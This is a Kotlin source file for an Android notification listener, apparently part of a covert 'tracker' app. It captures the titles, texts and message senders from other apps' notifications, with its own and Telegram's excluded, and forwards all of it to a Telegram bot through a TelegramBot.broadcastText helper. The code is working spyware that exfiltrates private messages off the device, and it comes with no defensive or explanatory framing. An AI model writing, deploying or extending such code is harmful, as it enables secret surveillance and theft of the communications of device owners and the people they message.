package com.example.tracker

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification

class NotifListener : NotificationListenerService() {

    private val blocked = setOf(
        "com.example.tracker",
        "org.telegram.messenger"
    )

    private val seen = HashSet<String>()

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName
        if (pkg in blocked) return

        val n = sbn.notification
        if (n.flags and Notification.FLAG_GROUP_SUMMARY != 0) return

        val ex = n.extras
        val title = ex.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
        val text  = ex.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
        val big   = ex.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString() ?: ""

        val messages = ex.getParcelableArray(Notification.EXTRA_MESSAGES)
        val lines = mutableListOf<String>()
        if (messages != null) {
            for (m in messages) {
                val b = m as? android.os.Bundle ?: continue
                val s = b.getCharSequence("sender")?.toString() ?: ""
                val t = b.getCharSequence("text")?.toString() ?: ""
                if (t.isNotBlank()) lines += if (s.isNotBlank()) "$s: $t" else t
            }
        }
        val content = when {
            lines.isNotEmpty() -> lines.joinToString("\n")
            big.isNotBlank() -> big
            else -> text
        }
        if (content.isBlank()) return

        val key = "$pkg|$title|$content"
        if (!seen.add(key)) return
        if (seen.size > 500) seen.clear()

        val appName = try {
            val pm = packageManager
            pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0)).toString()
        } catch (_: Exception) { pkg }

        TelegramBot.broadcastText(
            applicationContext,
            "📱 $appName\n👤 $title\n💬 $content"
        )
    }
}
